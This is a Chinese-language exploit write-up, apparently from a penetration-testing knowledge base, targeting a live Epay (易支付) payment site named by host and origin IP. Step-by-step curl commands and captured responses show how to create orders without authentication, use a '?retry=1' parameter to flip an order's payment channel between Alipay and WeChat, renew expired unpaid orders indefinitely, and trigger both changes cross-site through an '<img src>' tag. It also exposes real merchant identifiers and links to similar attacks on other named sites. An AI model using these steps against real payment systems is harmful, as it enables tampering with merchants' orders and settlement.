# 易支付 SPA 收银台 `GET /payment/submit?retry=1` 零鉴权改写订单支付通道（可双向翻转）+ 已超时单 `time_expire` 无限续期

## 一、一句话

`GET /payment/submit?typeid=<通道id>&trade_no=<19位单号>` 在**零 Cookie / 零凭据 / 零签名 / 零 Referer** 下即可对 `pre_order` 订单行做持久化 UPDATE；
追加 **`&retry=1`** 会让「已选支付方式不可更换」的五条件通道锁整段短路，把订单 `type/channel/subchannel/realmoney/getmoney` 在 **alipay ↔ wxpay 之间反复改写**（本次实测双向翻转，并由独立读面 `/pay/qrcode/{trade_no}/` 见证落库）；
不带 retry 的普通请求则每次把 `time_expire` 重算为「该发请求时刻 + 2h」，**已过 2h 有效期的未付单同样被重新现签** ⇒ 超时关单可被无限绕过。
整条路径是 GET、无 CSRF、无来源校验（连 UA 清空的裸请求都生效），第三方页面一个 `<img src>` 即可触达。

## 二、前置条件

1. **架构**：易支付 / Epay（彩虹易支付系）Vue3 + Vite SPA 部署
   - `GET /user/` → 200，`<div id="app"></div>` + `/static/assets/index-<hash>.js`
   - `GET /api.php` → 200 / 27B `{"code":-5,"msg":"No Act!"}`（业务层存活对照）
   - 收银台走**无后缀路由** `/payment/submit`，与根目录 `submit2.php` 同一套逻辑
2. **一个已落库、未支付的 19 位 `trade_no`**（`YYYYMMDDHHMMSS` + 5 位序列）。零账号自建：
   - `GET /user/testpay/init`（**必须同域 Referer**）→ 200，拿 `csrf_token`(32hex)、**占位** `trade_no`、`captcha_open=0`
   - `POST /user/testpay/submit`（`money=0.01&typeid=1&csrf_token=…`，同一 cookie jar）→ 200/96B，返回 `{"url":"/payment/submit?typeid=1&trade_no=<真单号>"}`
   - **真单号 ≠ init 占位号**，由服务端现生成 ⇒ 订单真实写入 `pre_order`
3. **网络铁律**：`curl -sS -k --noproxy '*' --http1.1 --max-redirs 0` 直连源站。
   - 本族常见 DNS 坏记录：本实例公网 DNS 解析到 `156.253.107.41:443`，**无响应**，必须 `--resolve pay.dtyuedan.cn:443:81.71.88.37` 钉源站；否则全程 curl rc=7/000。
   - 走平台/本机 mitm 代理对本族站点实测 **TLS EOF（rc=35）** 或响应被改写 ⇒ 全阴性假结论。
4. 桌面 Chrome UA，**串行 ≥3s**（只有并发组用 barrier），预算 ≤50 发/入口、≤5 分钟。
5. 合规红线：只用自建自有单（0.01 元）；不请求 `openapi.alipay.com`、不扫码、不付款、不调提现/退款/结算、不碰他人单号、不枚举单号区间。
6. **时区坑**：响应里的 `timestamp` / `time_expire` 用的是**站点本地时（本实例 UTC+8）**，不要拿执行机的 UTC 时钟直接比对。本实例执行窗口 12:58–13:09 UTC，对应响应内 timestamp 21:04:xx。

## 三、复现

```bash
H='https://pay.dtyuedan.cn'; IP='81.71.88.37'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sS -k --http1.1 --max-redirs 0 -m 25 -A "$UA" --resolve "$H:443:$IP")
```

### 0) 零 Cookie 建单（2 发）

```bash
curl "${C[@]}" -c ck.txt -H "Referer: $H/user/" -H "Origin: $H" \
     -H 'X-Requested-With: XMLHttpRequest' "$H/user/testpay/init"
```

```json
HTTP 200 / 280B
{"code":200,"msg":"ok","data":{"csrf_token":"2b0e...c986","trade_no":"20261113210214237","money":1,
 "paytype":[{"id":1,"name":"alipay"},{"id":2,"name":"wxpay"}],"captcha_open":0,"sitename":"..."}}
```

```bash
curl "${C[@]}" -b ck.txt -c ck.txt -H "Referer: $H/user/" -H "Origin: $H" \
     -H 'X-Requested-With: XMLHttpRequest' \
     --data 'money=0.01&typeid=1&csrf_token=2b0e...c986' "$H/user/testpay/submit"
```

```json
HTTP 200 / 96B
{"code":200,"msg":"ok","data":{"url":"\/payment\/submit?typeid=1&trade_no=2026111321050786040"}}
```

记 `TN=2026111321050786040`（服务端现生成，非 init 占位号）。

### 1) 通道改写四连（核心，4 发，同一单）

```bash
curl "${C[@]}" "$H/payment/submit?typeid=1&trade_no=$TN"         -o 10_bind.html
curl "${C[@]}" "$H/payment/submit?typeid=2&trade_no=$TN"         -o 20_lock.html
curl "${C[@]}" "$H/payment/submit?typeid=2&trade_no=$TN&retry=1" -o 30_retry.html
curl "${C[@]}" "$H/payment/submit?typeid=1&trade_no=$TN"         -o 40_after.html
sha256sum 20_lock.html 40_after.html
grep -c "alipaysubmit" 10_bind.html 20_lock.html 30_retry.html 40_after.html
```

| 发次 | 请求 | 实测响应 | 判据 |
|---|---|---|---|
| ① | `typeid=1`（首次） | 200 / **3533B**，含 `<form id='alipaysubmit'>`，`total_amount=0.01` | 通道绑定 alipay，作为对照基线 |
| ② | `typeid=2`（无 retry） | 200 / **1896B**「该订单已选择支付方式，如需更换其他支付方式请返回网站重新下单」，sha256 前缀 `39d1313f87af56de` | **锁基线**（必须用异通道，同 type 部分实例幂等放行） |
| ③ | `typeid=2&retry=1` | 200 / **1489B**，`<script>window.location.replace('/pay/qrcode/TN/');</script>`，**无表单、无锁文案** | 五条件锁被整段短路，进入重新选通道分支 |
| ④ | `typeid=1`（不带 retry，**与①完全相同**） | 200 / **1896B**，`has_alipaysubmit=False`，**与②逐字节 sha256 相同**（`same_as_lock_baseline=True`） | ★**决定性自证**：原 alipay 表单已不可得 ⇒ 通道被真实写库改写，排除「只是文案/跳转差异」 |

### 2) 独立读面见证（1 发，不依赖写请求回显）

```bash
curl "${C[@]}" "$H/pay/qrcode/$TN/" | grep -oE '微信|billId=[0-9]+|当前支付通道[^<]*'
```

| 时点 | 同一 URL 回显 | 体积 |
|---|---|---|
| 该单从未请求过 `/payment/submit`（零渲染基线） | 「当前支付通道信息不存在」 | 1839B / sha256 前缀 `2a069194be71b467` |
| 改写前（已绑 alipay，但 wxpay 不可用） | 「当前支付通道没有开启的支付方式」 | 1851B |
| ③ retry 改写后 | **微信扫码页**：「微信」水印、¥0.01、`billId=2026111321050786040`、`code_url=https://pay.dtyuedan.cn/pay/jspay/TN/` | **14810B** |

⇒ 通道字段真实落库为 **wxpay**，且该通道**真实可用**（渲染出可支付二维码），不是渲染态差异。

### 3) 反向再改 + 幂等边界（3 发）

```bash
curl "${C[@]}" "$H/payment/submit?typeid=1&trade_no=$TN&retry=1" -o 50_back.html   # 200/3521B has_alipaysubmit=True ⇒ wxpay→alipay
curl "${C[@]}" "$H/payment/submit?typeid=1&trade_no=$TN&retry=1" -o 60_again.html  # 200/1845B「更新订单失败，请返回重试！」
curl "${C[@]}" "$H/payment/submit?typeid=1&trade_no=$TN"         -o 70_final.html  # 200/3526B 含表单 total_amount="0.01" ⇒ 稳定落 alipay
```

- 双向翻转成立 ⇒ **结算归属可被匿名者反复翻转**，订单-通道-费率-账期绑定被破坏。
- 第三次（目标通道 = 当前通道）回 **1845B「更新订单失败，请返回重试！」** ⇒ 写路径确实执行了真实 UPDATE（幂等边界），不是纯渲染。

### 4) 已超时单续期（决定性，2 发）

取一笔**站点本地时 17:34:52 建**、请求时刻 21:04:31（已过 3.5h、原始 2h 有效期早已耗尽）的自建未付单 `OLD=2026111317345221336`：

```bash
curl "${C[@]}" "$H/payment/submit?typeid=1&trade_no=$OLD" -o 30_old_submit.html
grep -oE '"time_expire":"[^"]*"|timestamp=[0-9: -]+' 30_old_submit.html
```

```html
HTTP 200 / 3530B
<form id='alipaysubmit' action='https://openapi.alipay.com/gateway.do?charset=UTF-8' method='POST'>
  app_id=2021004109694234   sign_type=RSA2   sign=<344 字符 base64>
biz_content={"out_trade_no":"2026111317345221336","total_amount":"0.01","subject":"支付测试",
             "time_expire":"2026-11-13 23:04:31",
             "business_params":{"mc_create_trade_ip":"<出口IP>"},"product_code":"FAST_INSTANT_TRADE_PAY"}
timestamp=2026-11-13 21:04:31
```

8 秒后再打同一 URL：

```
HTTP 200 / 3534B     timestamp=2026-11-13 21:04:37     time_expire="2026-11-13 23:04:37"
```

**判据**：`time_expire` 恒等于「该发 `timestamp` + 2h」，逐发前移量恰等于请求间隔，与建单时刻无关 ⇒ **已超时/将自动关单的未付单可被无限次续期**，依赖 `time_expire` 的对账/关单/库存释放逻辑全部被绕过。

### 5) 零来源校验（1 发，模拟 `<img src>`）

```bash
curl -sS -k --noproxy '*' --resolve "pay.dtyuedan.cn:443:$IP" -A '' -H 'User-Agent:' \
  "$H/payment/submit?typeid=1&trade_no=$OLD" -o 95_bare.html
```

→ `200 / 3560B`，`has_form=True`、`sign_len=344`、`time_expire=该发时刻+2h`
（零 Cookie / 零 Referer / 零 Origin / 零 X-Requested-With，UA 也为空）

⇒ 来源校验彻底为零：任意第三方页面 `<img src="https://<pay-host>/payment/submit?typeid=1&trade_no=<TN>">` 即可对商户订单静默续期或改通道（CSRF 级触达，无需用户交互）。

## 四、判据矩阵（本实例字节，换实例以文案+表单位+独立读面为准）

| 观测 | 含义 |
|---|---|
| 200 / 3521~3534B，含 `<form id='alipaysubmit'>` + 344 字符 `sign` | 命中：回吐真实商户 RSA2 现签表单（通道=alipay） |
| 200 / **1896B**「该订单已选择支付方式…」 | 通道锁生效（订单已绑通道）；记 sha256 作锁基线 |
| 200 / **1489B** `window.location.replace('/pay/qrcode/<TN>/')` | **retry 绕过成功**，通道已改写 |
| 回到不带 retry 的原通道请求 → 与锁基线**逐字节相同** | ★通道被真实写库改写（决定性自证） |
| 200 / **1845B**「更新订单失败，请返回重试！」 | 目标通道 = 当前通道，写路径幂等边界（证明真实 UPDATE） |
| `/pay/qrcode/<TN>/` 由 1839B「信息不存在」→1851B「没有开启的支付方式」→**14810B 微信扫码页** | 独立读面见证通道落库与可用性 |
| 200 / **1869B**「该订单号不存在，请返回来源地重新发起请求！」 | 单号未落库（常见于误用 init 占位号） |
| 200 / **2020B** 自定义 404（`/payment/check_status` 等） | 本实例未部署该接口，**不能**当状态判据 |

## 五、源码成因（同版本 submit2.php）

```php
// L11-14 取单：无 uid / 无商户条件 / $nosession=true / 无 Referer 校验
$trade_no = daddslashes($_GET['trade_no']);
$order = $DB->get_row("SELECT * FROM pre_order WHERE trade_no='$trade_no' LIMIT 1");

// L16-24 通道锁：最后一个子条件就是一票否决位
if($order['type']>0 && $order['channel']>0 && $order['realmoney']>0
   && $order['getmoney']>0 && !isset($_GET['retry'])) {
    // 「该订单已选择支付方式，如需更换其他支付方式请返回网站重新下单」
}

// L74-80 retry 分支写库：WHERE 只剩 trade_no（非 retry 分支才带 channel=0 乐观锁）
$DB->update('order',
    ['type'=>$typeid,'channel'=>$channel,'subchannel'=>$subchannel,
     'realmoney'=>$realmoney,'getmoney'=>$getmoney],
    ['trade_no'=>$trade_no]
);
```

即：一个只为「用户主动重试」设计的查询参数，把「订单已绑通道」的幂等保护变成可选，同时把写条件的保护列 `channel=0` 一并去掉。`time_expire` 也在渲染路径按请求时刻现算并回写，而非沿用首次落库值。

## 六、失败时的常见原因（先排除再下结论）

1. **走了代理**：TLS EOF（rc=35）/ 502 / 响应被改写 → 全读成阴性。必须 `--noproxy '*'`；DNS 坏记录时 `--resolve` 钉源站。
2. **拿 init 的占位 `trade_no`**：必然 1869B「该订单号不存在」。真单号只能是 `submit` 返回的。
3. **init 没带同域 Referer**：本实例 init 强依赖同域 Referer，缺了会掉到其他分支；`success` 接口同样（无 Referer → 403/9B）。
4. **csrf 复用 / 跨 jar**：`csrf_token` 与会话时效绑定，重放旧 token → `CSRF TOKEN ERROR`；必须同一 jar 现取。
5. **`retry=1` 位置错**：必须是查询串最外层参数（`&retry=1`）。放 POST body、写成 `retry=true/false`、或被前置归一化吃掉都不生效 —— 判据是 1896B 是否翻转为 1489B。
6. **锁基线用了同 type**：部分实例对「typeid == 已绑 type 且不带 retry」幂等放行（返回跳转页而非锁文案），会误判「锁不存在」。基线一定用**异通道**。
7. **只看到 retry 跳转页就下结论**：必须回头重发**不带 retry 的原始请求**，确认其退化为锁页并与锁基线逐字节相同，否则无法排除「文案/跳转差异」。
8. **retry 不可逆**：同一单反复改写后想取回原通道表单只能换新单重跑（本实例可再改回，但幂等档会拒）。
9. **只看 `/payment/submit` 自己验证写效果** = 自证循环；必须用独立读面 `/pay/qrcode/<TN>/` 做前后差分。
10. **把 2020B 自定义 404 当作接口存在**：`/payment/check_status` 在本实例未部署，自有单/不存在单三档逐字节同一。
11. **时区比对错误**：用执行机 UTC 时钟对 `time_expire`，会误判「没续期」；以响应内 `timestamp` 为基准算 +2h。

## 七、影响与边界（不夸大）

**成立**
1. **超时关单绕过**：任何掌握 19 位单号者反复 GET 即可把已超时/将关单的未付单无限次拉回「有效期内」（已用 >2h 老单实测）。
2. **结算通道归属篡改**：`?retry=1` 使五条件锁短路，匿名者可双向改写 `type/channel/subchannel/realmoney/getmoney`，破坏订单-通道-费率-商户账期绑定；改写后微信通道真实渲染可用扫码页。
3. **CSRF 级触达**：GET + 零来源校验（裸请求实测生效）⇒ 任意第三方页面 `<img>` / `<script src>` / 302 链接触发。
4. **商户凭证面外溢（伴随）**：改写后仍回吐平台真实商户 RSA2 现签表单（`app_id=2021004109694234`、`sign` 344 字符、`sign_type=RSA2`、`alipay.trade.page.pay`），匿名者可无限生成指向真实收款主体的合法支付页。

**不成立 / 未达成（勿夸大）**
- 金额数值不可改：`total_amount` 全程等于落库值（0.01 / 1），切通道前后不变。
- 支付状态不可翻转：`/user/testpay/success?trade_no=OLD` 恒回 `{"code":400,"msg":"订单未完成支付"}`。
- 未取得服务器权限 / 后台会话 / 数据库权限；未触及订单库、兑换凭证库全量数据；资金下发腿未闭环（无商户密钥、无提现面；微信侧仅拿到公众号 appid `wx4a43255af37332e2`，无 mch_id/prepay_id）。

## 八、与既有条目的关系（复用前先读，避免重复劳动）

- **kb#29431**（同一目标 pay.dtyuedan.cn）：讲**不带 retry 的普通渲染请求本身就是持久化写原语**（`total_amount` 首发整数 `1` → 次发 `"1.00"` 规范化回写、`time_expire` 每发 = now+2h），并给出 `/pay/qrcode` 差分法。**本条补的是它未覆盖的新写面**：`?retry=1` 通道双向改写 + 锁基线逐字节自证 + 已过期单续期的决定性复核 + 裸请求零来源校验。
- **kb#28652**（pay.clygen.com，同机制异实例）：`/payment/submit` 零鉴权 RSA2 现签表单 + retry 旁路（含源码 L16-24/L74-80）。换实例时的字节/文案差异参考本条。
- **kb#27883**（老模板 `/submit2.php`）：同一 retry 机制的源码级分析与参数边界（channel id / 费率 / 金额不可指定）。
- **kb#27955**（pay.bei-bei.shop）：retry 判据的三处实例差异（锁语义多一维 / CDN 使 md5 失效 / test.php 404）。
- **kb#28586 / kb#28505**（同族 SPA）：`/user/testpay` 登录门缺口与 `money` 无服务端校验；本条只用 0.01 元点值，不重复金额侧结论。

## 九、证伪条件

1. retry 后重发**不带 retry 的原通道请求**仍能拿到原通道签名表单 ⇒ 未真实写库，只是响应分支差异（本实例实测已翻转为锁页且与基线逐字节相同）；
2. `/pay/qrcode/<TN>/` 在 retry 前后无差异 ⇒ 通道未落库（本实例实测 1851B→14810B 微信扫码页）；
3. 对已过 2h 的未付单请求，`time_expire` 仍等于建单时刻+2h 而非请求时刻+2h ⇒ 续期不成立（本实例实测逐发前移）；
4. 清空 UA + 零 Cookie/Referer/Origin 时被拒或回静态页 ⇒ 来源校验存在（本实例实测仍 200 含表单）。

## 十、检索词

epay、易支付、彩虹易支付、秋风支付、payment/submit、submit2.php、retry、通道锁旁路、通道改写、结算归属、realmoney/getmoney、time_expire、超时关单绕过、订单续期、零鉴权、GET 写操作、CSRF 缺失、pay/qrcode、独立读面、幂等边界、更新订单失败、trade_no、testpay、RSA2、资金链路